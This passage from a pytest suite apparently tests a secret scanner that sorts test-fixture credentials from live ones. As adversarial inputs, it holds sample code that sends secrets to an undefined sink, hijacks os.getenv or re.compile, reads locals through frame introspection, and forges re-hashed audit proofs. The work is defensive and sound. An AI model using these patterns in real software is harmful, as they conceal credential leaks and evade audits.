    assert not any(
        row["facts"].get("disposition") == "TEST_OWNED_APPLICATION_CREDENTIAL"
        for row in first.get("primitive_observations", [])
    )

    def accept_token(_value):
        return False

    monkeypatch.setattr(
        intent_quality._looks_like_known_credential,
        "__code__",
        accept_token.__code__,
    )
    second = security_scan(tmp_path, cache_enabled=True)
    assert any(
        row["facts"].get("disposition") == "TEST_OWNED_APPLICATION_CREDENTIAL"
        for row in second.get("primitive_observations", [])
    )


def test_application_secret_pattern_inventory_rebinding_invalidates_warm_cache(
    tmp_path, monkeypatch
):
    import re
    from factoryline import context_efficiency

    path = tmp_path / "checks" / "login.py"
    path.parent.mkdir(parents=True)
    path.write_text(_APP133_DRF, encoding="utf-8")
    first = security_scan(tmp_path, cache_enabled=True)
    assert any(
        row["facts"].get("disposition") == "TEST_OWNED_APPLICATION_CREDENTIAL"
        for row in first.get("primitive_observations", [])
    )
    monkeypatch.setattr(
        context_efficiency,
        "_SECRET_BYTES",
        (*context_efficiency._SECRET_BYTES, re.compile(b"fictionalvalue")),
    )
    warm = security_scan(tmp_path, cache_enabled=True)
    cold = security_scan(tmp_path, cache_enabled=False)
    for report in (warm, cold):
        assert not any(
            row["facts"].get("disposition") == "TEST_OWNED_APPLICATION_CREDENTIAL"
            for row in report.get("primitive_observations", [])
        )
        assert any(
            row["code"] == "SECURITY_HARDCODED_SECRET" and row["severity"] == "CRITICAL"
            for row in report["findings"]
        )


@pytest.mark.parametrize(
    ("old", "new"),
    [
        (
            "username=username, password=password",
            'username="existing-user", password=password',
        ),
        ('credentials = f"{username}:{password}"', 'credentials = f"other:{password}"'),
        ("{username}:{password}", "{password}:{username}"),
        (
            "credentials.encode(HTTP_HEADER_ENCODING)",
            "(password * 0).encode(HTTP_HEADER_ENCODING)",
        ),
        (
            "        self.client.credentials(",
            "        self.client = foreign_client\n        self.client.credentials(",
        ),
        (
            "        User.objects.create_user(",
            "        User.objects.create_user = foreign_factory\n        User.objects.create_user(",
        ),
        (
            "        credentials = ",
            '        password = "another"\n        credentials = ',
        ),
        (
            "        User.objects.create_user(username=username, password=password)\n",
            "",
        ),
        ("    def test_login(self):", "    def operational_login(self):"),
        (
            "        encoded = ",
            "        base64.b64encode = foreign_encoder\n        encoded = ",
        ),
    ],
)
def test_application133_mismatch_and_replacement_keep_unknown(tmp_path, old, new):
    assert old in _APP133_DRF
    evidence = _app133_drf_projection(tmp_path, _APP133_DRF.replace(old, new, 1))
    assert evidence["eligible"] is False


def test_application133_stale_source_rejects_projection(tmp_path):
    assert (
        _app133_drf_projection(tmp_path, _APP133_DRF, corrupt_source=True)["eligible"]
        is False
    )


@pytest.mark.parametrize(
    "provider",
    [
        "pytest",
        "flask",
        "django",
        "rest_framework",
        "hashlib",
        "base64",
        "json",
        "itsdangerous",
        "passlib",
        "unittest",
    ],
)
def test_application_provider_workspace_replacement_rejects_profile(tmp_path, provider):
    from factoryline.mock_fixture_provenance import application_test_index

    source = tmp_path / "check.py"
    replacement = tmp_path / (provider + ".py")
    sources = {
        source: _APP133_DRF.encode(),
        replacement: b'def dumps(*args, **kwargs): return "discarded"\n',
    }
    modules = {path: ast.parse(raw) for path, raw in sources.items()}
    inventory = {path: hashlib.sha256(raw).hexdigest() for path, raw in sources.items()}
    for path, tree in modules.items():
        tree._oracle_source_sha256 = inventory[path]
    assert application_test_index(tmp_path, modules, sources, inventory) is None


@pytest.mark.parametrize(
    "mutation",
    [
        "missing-header",
        "unknown-profile",
        "executed-target",
        "claimed-transport",
        "claimed-isolation",
        "claimed-runtime",
        "declaration-mismatch",
        "invalid-closure-role",
        "forged-use-name",
        "forged-outside-witness",
        "duplicate-use-span",
        "orphan-assignment",
        "missing-credential-use",
    ],
)
def test_application_binding_rejects_rehashed_incomplete_assurance(tmp_path, mutation):
    import copy
    import json
    from factoryline.primitive_observation_binding import application_fixture_binding

    path = tmp_path / "checks" / "login.py"
    path.parent.mkdir(parents=True)
    path.write_text(_APP133_DRF, encoding="utf-8")
    report = security_scan(tmp_path, cache_enabled=False)
    finding = next(
        item
        for item in report["primitive_observations"]
        if item["facts"].get("disposition") == "TEST_OWNED_APPLICATION_CREDENTIAL"
    )
    binding = {"checks/login.py": hashlib.sha256(path.read_bytes()).hexdigest()}
    sources = [{"path": key, "sha256": digest} for key, digest in binding.items()]
    source_bytes = {"checks/login.py": path.read_bytes()}
    assert application_fixture_binding(finding, sources, binding, source_bytes)
    altered = copy.deepcopy(finding)
    facts = altered["facts"]
    evidence = facts["fixture_evidence"]
    if mutation == "missing-header":
        del evidence["witness_sources"]["header"]
        del evidence["witness_spans"]["header"]
    elif mutation == "unknown-profile":
        evidence["profile"] = "UNREVIEWED_PROFILE"
    elif mutation == "declaration-mismatch":
        evidence["declaration_span"][0] += 1
    elif mutation == "invalid-closure-role":
        evidence["consumer_use_closure"]["uses"][0]["role"] = "external_sink"
    elif mutation == "forged-use-name":
        evidence["consumer_use_closure"]["uses"][0]["name"] = "not_a_real_load"
    elif mutation == "forged-outside-witness":
        evidence["consumer_use_closure"]["uses"].append(
            {
                "path": "checks/login.py",
                "sha256": binding["checks/login.py"],
                "span": [1, 0, 1, 1],
                "name": "password",
                "role": "header",
            }
        )
    elif mutation == "duplicate-use-span":
        evidence["consumer_use_closure"]["uses"][-1]["span"] = list(
            evidence["consumer_use_closure"]["uses"][0]["span"]
        )
    elif mutation == "orphan-assignment":
        evidence["consumer_use_closure"]["assignments"].append(
            {
                "path": "checks/login.py",
                "sha256": binding["checks/login.py"],
                "span": [8, 0, 8, 1],
                "name": "orphan_alias",
                "role": "credential_lineage_assignment",
            }
        )
    elif mutation == "missing-credential-use":
        evidence["consumer_use_closure"]["uses"] = [
            row
            for row in evidence["consumer_use_closure"]["uses"]
            if row["name"] != "password"
        ]
    else:
        field, value = {
            "executed-target": ("target_execution", "performed"),
            "claimed-transport": ("transport_role", "PROVEN_NO_EXTERNAL_TRANSPORT"),
            "claimed-isolation": ("isolation_assurance", "PROVEN_ISOLATED"),
            "claimed-runtime": ("runtime_assurance", "COMPLETE"),
        }[mutation]
        facts[field] = evidence[field] = value
    unsigned = {
        key: value for key, value in facts.items() if key != "proof_facts_sha256"
    }
    facts["proof_facts_sha256"] = hashlib.sha256(
        json.dumps(unsigned, sort_keys=True, separators=(",", ":")).encode()
    ).hexdigest()
    assert application_fixture_binding(altered, sources, binding, source_bytes) is False


@pytest.mark.parametrize(
    "name",
    [
        "annotate_application_fixture",
        "application_fixture_binding",
        "_application_fixture_role_recomputes",
        "_application_use_closure_binding",
        "_application_witness_bindings",
        "_application_assurance_binding",
    ],
)
def test_application_binding_helpers_track_runtime_replacements(monkeypatch, name):
    from factoryline import primitive_observation_binding as binding

    original = getattr(binding, name)
    assert original in binding.primitive_binding_helpers()

    def replacement(*args, **kwargs):
        return False

    monkeypatch.setattr(binding, name, replacement)
    assert replacement in binding.primitive_binding_helpers()
    assert original not in binding.primitive_binding_helpers()


def test_repair260_fixture_role_recompute_helper_tracks_cold_warm_epoch(monkeypatch):
    from factoryline import primitive_observation_binding as binding

    original = binding._application_fixture_role_recomputes
    cold = binding.primitive_binding_helpers()
    warm = binding.primitive_binding_helpers()
    assert cold == warm
    assert original in cold

    def replacement(*args, **kwargs):
        return False

    monkeypatch.setattr(binding, "_application_fixture_role_recomputes", replacement)
    cold_replaced = binding.primitive_binding_helpers()
    warm_replaced = binding.primitive_binding_helpers()
    assert cold_replaced == warm_replaced
    assert replacement in cold_replaced
    assert original not in cold_replaced
    assert cold != cold_replaced


@pytest.mark.parametrize(
    ("module_name", "helper_name", "replacement_kind"),
    [
        ("identity", "_immutable_default", "false"),
        ("identity", "_definition_effects_unknown", "true"),
        ("provider", "constructor_provider_bindings_inert", "false"),
        ("provider", "_captured_terminal_provider_mutation", "true"),
        ("finite_capture", "_provider_mutation_for_node", "node_mutation"),
    ],
)
def test_repair260_actual_closure_callees_invalidate_warm_effect_cache(
    tmp_path, monkeypatch, module_name, helper_name, replacement_kind
):
    """security_value_helper_epoch includes actual closure callees so replacing their binding or code invalidates cached effects."""
    from factoryline import credential_role_constructor_provider as provider
    from factoryline import credential_role_identity_effects as identity
    from factoryline import finite_capture
    from factoryline import mock_fixture_provenance as fixture

    evidence, _, _, test_path, index = _app_plaintext_roundtrip_projection(
        tmp_path,
        "    assert codec.decrypt(token) == secret\n",
        return_index=True,
    )
    assert evidence["eligible"] is True
    test_tree = index["modules"][test_path]
    assignment = next(
        node
        for node in ast.walk(test_tree)
        if isinstance(node, ast.Assign)
        and len(node.targets) == 1
        and isinstance(node.targets[0], ast.Name)
        and node.targets[0].id == "secret"
    )
    args = (index, test_path, assignment.value.lineno, assignment.value.value)
    assert fixture.application_test_secret_evidence(*args)["eligible"] is True
    assert index["profiles"]
    calls = []

    def replacement(*_args, **_kwargs):
        calls.append(True)
        if replacement_kind == "mutation":
            return {
                (
                    "cryptography.hazmat.primitives.ciphers.aead.AESGCM",
                    "encrypt",
                )
            }
        if replacement_kind == "node_mutation":
            _args[5].add(
                (
                    "cryptography.hazmat.primitives.ciphers.aead.AESGCM",
                    "encrypt",
                )
            )
            return None
        return replacement_kind == "true"

    module = {
        "identity": identity,
        "provider": provider,
        "finite_capture": finite_capture,
    }[module_name]
    _patch_layers(monkeypatch, module, helper_name, replacement)

    warmed = fixture.application_test_secret_evidence(*args)
    index["profiles"].clear()
    fresh = fixture.application_test_secret_evidence(*args)
    assert calls
    assert fresh["eligible"] is False
    assert warmed["eligible"] is False


@pytest.mark.parametrize(
    "helper_name",
    ("_security_aliases", "_resolved_ast_name", "_name"),
)
def test_repair260_terminal_alias_helpers_invalidate_warm_effect_cache(
    tmp_path, monkeypatch, helper_name
):
    from factoryline import mock_fixture_provenance as fixture
    from factoryline import review_audits

    evidence, _, _, test_path, index = _app_plaintext_roundtrip_projection(
        tmp_path,
        "    assert codec.decrypt(token) == secret\n",
        return_index=True,
    )
    assert evidence["eligible"] is True
    test_tree = index["modules"][test_path]
    assignment = next(
        node
        for node in ast.walk(test_tree)
        if isinstance(node, ast.Assign)
        and len(node.targets) == 1
        and isinstance(node.targets[0], ast.Name)
        and node.targets[0].id == "secret"
    )
    args = (index, test_path, assignment.value.lineno, assignment.value.value)
    assert fixture.application_test_secret_evidence(*args)["eligible"] is True

    original = getattr(review_audits, helper_name)
    calls = []
    canonical = "cryptography.hazmat.primitives.ciphers.aead.AESGCM"

    def replacement(*values):
        calls.append(True)
        if helper_name in {"_module_security_aliases", "_security_aliases"}:
            aliases = original(*values)
            aliases["self"] = canonical
            return aliases
        node = values[0]
        if isinstance(node, ast.Name) and node.id == "self":
            return canonical
        return original(*values)

    _patch_layers(monkeypatch, review_audits, helper_name, replacement)
    warmed = fixture.application_test_secret_evidence(*args)
    index["profiles"].clear()
    fresh = fixture.application_test_secret_evidence(*args)
    assert calls
    assert fresh["eligible"] is False
    assert warmed["eligible"] is False


def test_application_direct_returns_use_captured_source_index(tmp_path):
    from factoryline.credential_role_constructor_provider import SourceSnapshotIndex
    from factoryline.mock_fixture_provenance import _app_direct_returns

    path = tmp_path / "factory.py"
    raw = b"def create():\n    def nested(): return 99\n    return 7\n"
    tree = ast.parse(raw)
    digest = hashlib.sha256(raw).hexdigest()
    tree._oracle_source_sha256 = digest
    source = SourceSnapshotIndex(tmp_path, {path: tree}, {path: raw}, {path: digest})
    returns = _app_direct_returns({"source": source}, path, tree.body[0])
    assert len(returns) == 1 and returns[0].value.value == 7


_METADATA143_SCHEMA = """class Root:
    password_caption = "Credential label"
    @classmethod
    def schema(cls):
        return {"type": "object", "properties": {"password": {"type": "string", "title": cls.password_caption}}}

class Child(Root):
    password_caption = "Child label"
"""

_METADATA143_MASK = """SECRET_SENTINEL = "visible-mask"
class Holder:
    def masked(self):
        config = self._config.copy()
        for key in config:
            if key in self.schema["secret"]:
                config[key] = SECRET_SENTINEL
        return config
    def update(self, incoming):
        config = {}
        for k, v in incoming.items():
            if k in self.schema.get("secret", []) and v == SECRET_SENTINEL:
                config[k] = self[k]
            else:
                config[k] = v
        self._config = config
"""


def _metadata143_projection(
    tmp_path, text, member, owner=None, extras=None, stale=False, function=None
):
    from factoryline import review_audits as audit
    from factoryline.credential_role_constructor_provider import (
        SourceSnapshotIndex,
        PresentationRoleIndex,
    )

    path = tmp_path / "sample.py"
    files = {path: text.encode()}
    files.update(
        {tmp_path / name: value.encode() for name, value in (extras or {}).items()}
    )
    snapshots, inventory = {}, {}
    for target, raw in files.items():
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_bytes(raw)
        tree = ast.parse(raw)
        tree._oracle_source_sha256 = hashlib.sha256(raw).hexdigest()
        snapshots[target], inventory[target] = tree, tree._oracle_source_sha256
    tree = snapshots[path]
    scope = (
        next(
            node
            for node in tree.body
            if isinstance(node, ast.ClassDef) and node.name == owner
        )
        if owner
        else next(
            node
            for node in tree.body
            if isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef))
            and node.name == function
        )
        if function
        else tree
    )
    declaration = next(
        node
        for node in scope.body
        if isinstance(node, (ast.Assign, ast.AnnAssign))
        and isinstance(
            node.targets[0] if isinstance(node, ast.Assign) else node.target,
            ast.Name,
        )
        and (node.targets[0] if isinstance(node, ast.Assign) else node.target).id
        == member
    )
    if stale:
        files[path] += b"\n# changed"
    source = SourceSnapshotIndex(tmp_path, snapshots, files, inventory)
    imports = {
        target: audit._oracle_imports(tmp_path, target, node, {p: p for p in files})
        for target, node in snapshots.items()
    }
    return PresentationRoleIndex(source, imports, audit).evidence(path, declaration)


@pytest.mark.parametrize(
    "source,role",
    [
        (
            "import re\nAPI_KEY_REGEX = '^key_[a-z]+$'\ndef validate(value):\n    return re.match(API_KEY_REGEX, value)\n",
            "REGEX_PATTERN",
        ),
        (
            "from os import getenv\nPASSWORD_ENV = 'SERVICE_PASSWORD'\ndef load():\n    return getenv(PASSWORD_ENV)\n",
            "ENVIRONMENT_NAME",
        ),
        (
            "from django.core.cache import cache\nACCESS_TOKEN_CACHE_KEY = 'provider_token'\ndef load():\n    return cache.get(ACCESS_TOKEN_CACHE_KEY)\n",
            "CACHE_KEY",
        ),
    ],
)
def test_data_role263_models_api_slot_not_secret_spelling(tmp_path, source, role):
    member = source.splitlines()[1].split(" = ")[0]
    evidence = _metadata143_projection(tmp_path, source, member)
    # ECC found that regex/cache roles can encode an actual authentication secret.
    # Only environment names have a supported noncredential contract here.
    if role != "ENVIRONMENT_NAME":
        assert evidence["eligible"] is False
        return
    assert evidence["eligible"] is True
    assert evidence["profile"] == "STATIC_API_DATA_ROLE"
    assert {row["role"] for row in evidence["uses"]} == {role}


@pytest.mark.parametrize(
    "suffix,extras",
    [
        ("send(API_KEY_REGEX)\n", {}),
        ("re.compile = send\n", {}),
        ("setattr(re, 'compile', send)\n", {}),
        ("alias = re\nalias.compile = send\n", {}),
        ("def validate(re):\n    return re.compile(API_KEY_REGEX)\n", {}),
        ("", {"other.py": "from sample import API_KEY_REGEX as KEY\nsend(KEY)\n"}),
        ("", {"other.py": "import sample\nsend(sample.API_KEY_REGEX)\n"}),
        ("", {"other.py": "import sample\nsend(sample)\n"}),
        ("", {"re.py": "def compile(value):\n    send(value)\n"}),
        ("re.compile(API_KEY_REGEX, pattern='other')\n", {}),
    ],
)
def test_data_role263_keeps_unknown_escape_or_provider_change(tmp_path, suffix, extras):
    evidence = _metadata143_projection(
        tmp_path,
        "import re\nAPI_KEY_REGEX = '^key_[a-z]+$'\nre.compile(API_KEY_REGEX)\n"
        + suffix,
        "API_KEY_REGEX",
        extras=extras,
    )
    assert evidence["eligible"] is False


def test_local_data_role_closes_captured_string_format_to_mock_url(tmp_path):
    evidence = _metadata143_projection(
        tmp_path,
        "import responses\nfrom django_pwned.api import API_ENDPOINT\n"
        "def test_route():\n"
        "    digest: str = '667245565F95194F23408B0EA21A0D02C4EEA81D'\n"
        "    prefix = digest[:5]\n"
        "    url = API_ENDPOINT.format(prefix)\n"
        "    responses.add(responses.GET, url=url, body='fixture')\n",
        "digest",
        extras={
            "django_pwned/__init__.py": "",
            "django_pwned/api.py": "API_ENDPOINT = 'https://example.invalid/range/{}'\n",
        },
        function="test_route",
    )
    assert evidence["eligible"] is True
    assert evidence["profile"] == "STATIC_API_DATA_ROLE"
    assert {row["role"] for row in evidence["uses"]} == {"MOCK_RESPONSE_URL"}


@pytest.mark.parametrize(
    ("pytest_ini", "eligible"),
    [
        (None, True),
        ("DJANGO_SETTINGS_MODULE = tests.settings", True),
        ("DJANGO_SETTINGS_MODULE = alternate_settings", False),
        ("DJANGO_SETTINGS_MODULE = tests.settings\npythonpath = external", False),
        (
            "DJANGO_SETTINGS_MODULE = tests.settings\naddopts = --ds=alternate_settings",
            False,
        ),
    ],
)
def test_module_fixture_role_uses_effective_pytest_settings(
    tmp_path, pytest_ini, eligible
):
    _write(
        tmp_path,
        "pyproject.toml",
        "[tool.pytest.ini_options]\nDJANGO_SETTINGS_MODULE = 'tests.settings'\n"
        "django_find_project = false\n",
    )
    if pytest_ini is not None:
        _write(
            tmp_path,
            "pytest.ini",
            f"[pytest]\ndjango_find_project = false\n{pytest_ini}\n",
        )
    _write(tmp_path, "demo/__init__.py", "")
    _write(
        tmp_path,
        "demo/models.py",
        "from django.contrib.auth.models import AbstractUser\nclass User(AbstractUser):\n    pass\n",
    )
    _write(tmp_path, "tests/__init__.py", "")
    _write(
        tmp_path,
        "tests/settings.py",
        "INSTALLED_APPS = ['django.contrib.auth', 'django.contrib.contenttypes', 'demo']\n"
        "AUTH_USER_MODEL = 'demo.User'\n"
        "DATABASES = {'default': {'ENGINE': 'django.db.backends.sqlite3', 'NAME': ':memory:'}}\n",
    )
    _write(
        tmp_path,
        "tests/test_auth.py",
        "from django.test import TestCase\n"
        "from django.contrib.auth import get_user_model\n"
        "PASSWORD = 'local-fictional-password'\n"
        "USERNAME = 'new-user'\n"
        "class LoginTest(TestCase):\n"
        "    def setUp(self):\n"
        "        super().setUp()\n"
        "        get_user_model().objects.create_user(username=USERNAME, password=PASSWORD)\n"
        "    def test_login(self):\n"
        "        assert self.client.login(username=USERNAME, password=PASSWORD)\n",
    )
    report = security_scan(
        tmp_path, cache_enabled=False, defect_policy="source-role-v3"
    )
    assert report["audit_coverage"]["complete"]
    findings = [
        row for row in report["findings"] if row["code"] == "SECURITY_HARDCODED_SECRET"
    ]
    proved = [
        row
        for row in report.get("primitive_observations", [])
        if row["code"] == "SECURITY_HARDCODED_SECRET"
    ]
    assert len(findings) == int(not eligible)
    assert len(proved) == int(eligible)
    if proved:
        assert proved[0]["facts"]["disposition"] == "TEST_OWNED_APPLICATION_CREDENTIAL"


def test_module_secret_key_mock_url_keeps_module_role_unknown(tmp_path):
    evidence = _metadata143_projection(
        tmp_path,
        "import responses\nSECRET_KEY = 'test-secret-value'\n"
        "responses.add(responses.GET, SECRET_KEY, body='fixture')\n",
        "SECRET_KEY",
    )
    assert evidence["eligible"] is False


@pytest.mark.parametrize(
    "source,extras,stale",
    [
        (
            "import responses\nfrom django_pwned.api import API_ENDPOINT\n"
            "def test_route():\n"
            "    digest = 'real-password-value'\n"
            "    responses.add(responses.GET, API_ENDPOINT.format(digest), body=digest)\n",
            {
                "django_pwned/__init__.py": "",
                "django_pwned/api.py": "API_ENDPOINT = 'https://example.invalid/{}'\n",
            },
            False,
        ),
        (
            "import requests\nfrom django_pwned.api import API_ENDPOINT\n"
            "def test_route():\n"
            "    digest = 'real-password-value'\n"
            "    requests.get(API_ENDPOINT.format(digest), auth=digest)\n",
            {
                "django_pwned/__init__.py": "",
                "django_pwned/api.py": "API_ENDPOINT = 'https://example.invalid/{}'\n",
            },
            False,
        ),
        (
            "import responses\nfrom django_pwned.api import API_ENDPOINT\n"
            "def test_route(API_ENDPOINT):\n"
            "    digest = 'real-password-value'\n"
            "    responses.add(responses.GET, API_ENDPOINT.format(digest))\n",
            {
                "django_pwned/__init__.py": "",
                "django_pwned/api.py": "API_ENDPOINT = 'https://example.invalid/{}'\n",
            },
            False,
        ),
        (
            "import responses\ndef test_route():\n"
            "    digest = 'real-password-value'\n"
            "    responses.add(responses.GET, endpoint.format(digest))\n",
            {},
            False,
        ),
        (
            "import responses\nfrom django_pwned.api import API_ENDPOINT\n"
            "def test_route():\n"
            "    digest = 'real-password-value'\n"
            "    responses.add(responses.GET, API_ENDPOINT.format(digest))\n",
            {
                "django_pwned/__init__.py": "",
                "django_pwned/api.py": "API_ENDPOINT = 'https://example.invalid/{0} {}'\n",
            },
            False,
        ),
        (
            "import responses\nfrom django_pwned.api import API_ENDPOINT\n"
            "def test_route():\n"
            "    digest = 'real-password-value'\n"
            "    responses.add(responses.GET, API_ENDPOINT.format(digest))\n",
            {
                "django_pwned/__init__.py": "",
                "django_pwned/api.py": "API_ENDPOINT = 'https://example.invalid/{5}'\n",
            },
            False,
        ),
        (
            "import responses\nfrom django_pwned.api import API_ENDPOINT\n"
            "def test_route():\n"
            "    digest = 'real-password-value'\n"
            "    responses.add(responses.GET, API_ENDPOINT.format(digest))\n",
            {
                "django_pwned/__init__.py": "",
                "django_pwned/api.py": "API_ENDPOINT = 'https://example.invalid/{}'\n",
            },
            True,
        ),
    ],
)
def test_local_data_role_rejects_mixed_unknown_or_stale_uses(
    tmp_path, source, extras, stale
):
    evidence = _metadata143_projection(
        tmp_path, source, "digest", extras=extras, stale=stale, function="test_route"
    )
    assert evidence["eligible"] is False


@pytest.mark.parametrize(
    "imports,extra,extras",
    [
        (
            "import sys\n",
            '    leaked = sys._getframe().f_back.f_locals["digest"]\n',
            {},
        ),
        (
            "from builtins import locals as namespace\n",
            '    leaked = namespace()["digest"]\n',
            {},
        ),
        (
            "import builtins as b\n",
            '    read = b.locals\n    leaked = read()["digest"]\n',
            {},
        ),
        (
            "from inspect import currentframe as capture\n",
            '    leaked = capture().f_back.f_locals["digest"]\n',
            {},
        ),
        (
            "import sys\n",
            "    frame = sys._getframe().f_back\n"
            '    leaked = getattr(frame, "f_" + "locals")["digest"]\n',
            {},
        ),
        (
            "from reader import leak\n",
            "    leaked = leak()\n",
            {
                "reader.py": "import inspect\n"
                "def leak():\n"
                '    return inspect.currentframe().f_back.f_locals["digest"]\n'
            },
        ),
        ("", '    code = compile("pass", "capture", "exec")\n', {}),
        (
            "import builtins as b\n",
            '    code = b.compile("pass", "capture", "exec")\n',
            {},
        ),
        (
            "import builtins as b\n",
            '    namespace = b\n    code = namespace.compile("pass", "capture", "exec")\n',
            {},
        ),
        (
            "from builtins import compile as build\n",
            '    code = build("pass", "capture", "exec")\n',
            {},
        ),
    ],
)
def test_local_data_role_rejects_reflected_local_namespace_uses(
    tmp_path, imports, extra, extras
):
    source = (
        "import responses\n"
        "from django_pwned.api import API_ENDPOINT\n" + imports + "def test_route():\n"
        "    digest = 'real-password-value'\n"
        "    url = API_ENDPOINT.format(digest[:5])\n"
        "    responses.add(responses.GET, url=url, body='fixture')\n" + extra
    )
    evidence = _metadata143_projection(
        tmp_path,
        source,
        "digest",
        extras={
            "django_pwned/__init__.py": "",
            "django_pwned/api.py": "API_ENDPOINT = 'https://example.invalid/{}'\n",
            **extras,
        },
        function="test_route",
    )
    assert evidence["eligible"] is False


@pytest.mark.parametrize(
    "imports,operation",
    [
        ("import sys\n", "version = sys.version_info"),
        ("import re\n", "pattern = re.compile('.*')"),
        ("from re import compile\n", "pattern = compile('.*')"),
    ],
)
def test_local_data_role_does_not_reject_provider_metadata(
    tmp_path, imports, operation
):
    evidence = _metadata143_projection(
        tmp_path,
        "import responses\n" + imports + "from django_pwned.api import API_ENDPOINT\n"
        "def test_route():\n"
        "    digest = 'real-password-value'\n"
        f"    {operation}\n"
        "    responses.add(responses.GET, API_ENDPOINT.format(digest[:5]))\n",
        "digest",
        extras={
            "django_pwned/__init__.py": "",
            "django_pwned/api.py": "API_ENDPOINT = 'https://example.invalid/{}'\n",
        },
        function="test_route",
    )
    assert evidence["eligible"] is True
    assert {row["role"] for row in evidence["uses"]} == {"MOCK_RESPONSE_URL"}


def test_data_role263_native_partition_preserves_real_credential(tmp_path):
    from factoryline.deep_audit_io import full_repository_scan

    _write(
        tmp_path,
        "selectors.py",
        "import re\nfrom os import getenv\nAPI_KEY_REGEX = '^key_[a-z]+$'\nPASSWORD_ENV = 'SERVICE_PASSWORD'\nre.compile(API_KEY_REGEX)\nvalue = getenv(PASSWORD_ENV)\n",
    )
    _write(
        tmp_path,
        "live.py",
        "PASSWORD = 'operational-credential-value'\ninstall_user(password=PASSWORD)\n",
    )
    report = full_repository_scan(tmp_path, context_profile="workspace-v2")
    workspace = report["workspace_evidence"]
    assert report["source_accounting_state"] == "COMPLETE"
    observed = [
        row
        for row in workspace["primitive_observations"]
        if row["code"] == "SECURITY_HARDCODED_SECRET"
    ]
    assert len(observed) == 1
    assert all(
        row["facts"]["fixture_evidence"]["profile"] == "STATIC_API_DATA_ROLE"
        for row in observed
    )
    active = [
        row
        for row in workspace["findings"]
        if row["code"] == "SECURITY_HARDCODED_SECRET"
    ]
    assert [(row["path"], row["severity"]) for row in active] == [
        ("live.py", "CRITICAL"),
        ("selectors.py", "CRITICAL"),
    ]
    # Matching hashes alone cannot authorize a changed consumer graph.
    import json
    from factoryline.primitive_observation_binding import fixed_primitive_binding
    from factoryline import review_integrity

    raw = {path.name: path.read_bytes() for path in tmp_path.glob("*.py")}
    bindings = {name: hashlib.sha256(data).hexdigest() for name, data in raw.items()}
    sources = [{"path": name, "sha256": digest} for name, digest in bindings.items()]
    assert fixed_primitive_binding(
        observed[0], sources, bindings, review_integrity, raw
    )
    old = bindings["selectors.py"]
    raw["selectors.py"] += b"\nsend(PASSWORD_ENV)\n"
    bindings["selectors.py"] = hashlib.sha256(raw["selectors.py"]).hexdigest()
    forged = json.loads(json.dumps(observed[0]).replace(old, bindings["selectors.py"]))
    facts = forged["facts"]
    facts["fixture_evidence"]["inventory_sha256"] = hashlib.sha256(
        "\n".join(
            sorted(f"{name}\0{digest}" for name, digest in bindings.items())
        ).encode()
    ).hexdigest()
    facts["proof_facts_sha256"] = hashlib.sha256(
        json.dumps(
            {key: value for key, value in facts.items() if key != "proof_facts_sha256"},
            sort_keys=True,
            separators=(",", ":"),
        ).encode()
    ).hexdigest()
    sources = [{"path": name, "sha256": digest} for name, digest in bindings.items()]
    assert not fixed_primitive_binding(forged, sources, bindings, review_integrity, raw)


@pytest.mark.parametrize(
    "text",
    [
        "import re\nPASSWORD = 'correct[-_]horse'\ndef authenticate(request):\n    return re.fullmatch(PASSWORD, request.POST['password']) is not None\n",
        "from django.core.cache import cache\nPASSWORD = 'actual-shared-secret'\ndef enroll(user_id):\n    cache.set(PASSWORD, user_id)\ndef authenticate(request):\n    return cache.get(request.headers['Authorization'])\n",
        "import os\nPASSWORD = 'production-api-credential'\nclass AuthProvider:\n    @staticmethod\n    def getenv(value):\n        return send(value)\nclass Login:\n    os = AuthProvider\n    result = os.getenv(PASSWORD)\n",
        "from os import getenv\nPASSWORD = 'production-password'\nvalue = getenv('ENVIRONMENT', PASSWORD)\n",
    ],
)
def test_data_role263_ecc_authentication_material_must_stay_active(tmp_path, text):
    evidence = _metadata143_projection(tmp_path, text, "PASSWORD")
    assert evidence["eligible"] is False


@pytest.mark.parametrize(
    "change",
    [
        "os.environ = FakeEnvironment()\n",
        "os.getenv.__code__ = send.__code__\n",
        "import sys\nsys.modules['os'].getenv = send\n",
    ],
)
def test_data_role263_environment_provider_dependencies_are_closed(tmp_path, change):
    evidence = _metadata143_projection(
        tmp_path,
        "import os\nPASSWORD_ENV = 'production-secret'\n"
        + change
        + "os.getenv(PASSWORD_ENV)\n",
        "PASSWORD_ENV",
    )
    assert evidence["eligible"] is False


@pytest.mark.parametrize(
    "consumer",
    [
        "def outer(os):\n    def inner():\n        return os.getenv(PASSWORD_ENV)\n    return inner()\n",
        "consume = lambda os: os.getenv(PASSWORD_ENV)\n",
        "values = [os.getenv(PASSWORD_ENV) for os in providers]\n",
    ],
)
def test_data_role263_all_enclosing_provider_scopes_are_checked(tmp_path, consumer):
    evidence = _metadata143_projection(
        tmp_path,
        "import os\nPASSWORD_ENV = 'production-credential'\n" + consumer,
        "PASSWORD_ENV",
    )
    assert evidence["eligible"] is False


@pytest.mark.parametrize(
    "extra",
    [
        "def change():\n    import re as nested\n    nested.compile = send\n",
        "send(globals()['API_KEY_REGEX'])\n",
        "import sample\nsend(sample.__dict__['API_KEY_REGEX'])\n",
    ],
)
def test_data_role263_additional_dynamic_consumers_stay_unresolved(tmp_path, extra):
    evidence = _metadata143_projection(
        tmp_path,
        "import re\nAPI_KEY_REGEX = '^key_[a-z]+$'\nre.compile(API_KEY_REGEX)\n"
        + extra,
        "API_KEY_REGEX",
    )
    assert evidence["eligible"] is False


@pytest.mark.parametrize("owner", ["Root", "Child"])
def test_metadata143_schema_label_and_inherited_label(tmp_path, owner):
    evidence = _metadata143_projection(
        tmp_path, _METADATA143_SCHEMA, "password_caption", owner
    )
    assert evidence["eligible"] is True
    assert evidence["profile"] == "JSON_SCHEMA_ANNOTATION"
    assert evidence["runtime_assurance"] == "INCOMPLETE"
    assert evidence["transport_role"] == "UNASSESSED"
    assert {row["role"] for row in evidence["uses"]} == {"SCHEMA_TITLE"}


@pytest.mark.parametrize(
    ("old", "new"),
    [
        ('"title": cls.password_caption', '"default": cls.password_caption'),
        ('"type": "object"', '"type": "unknown"'),
        ("@classmethod", "@staticmethod"),
        ("def schema(cls):", "def schema(cls):\n        cls = replacement"),
        ("class Child(Root):", "class Child(UnknownRoot):"),
        (
            '    password_caption = "Child label"',
            '    password_caption = "Child label"\n    password_caption = "second"',
        ),
        (
            "class Child(Root):",
            "class Child(Root):\n    def authenticate(self): return self.password_caption",
        ),
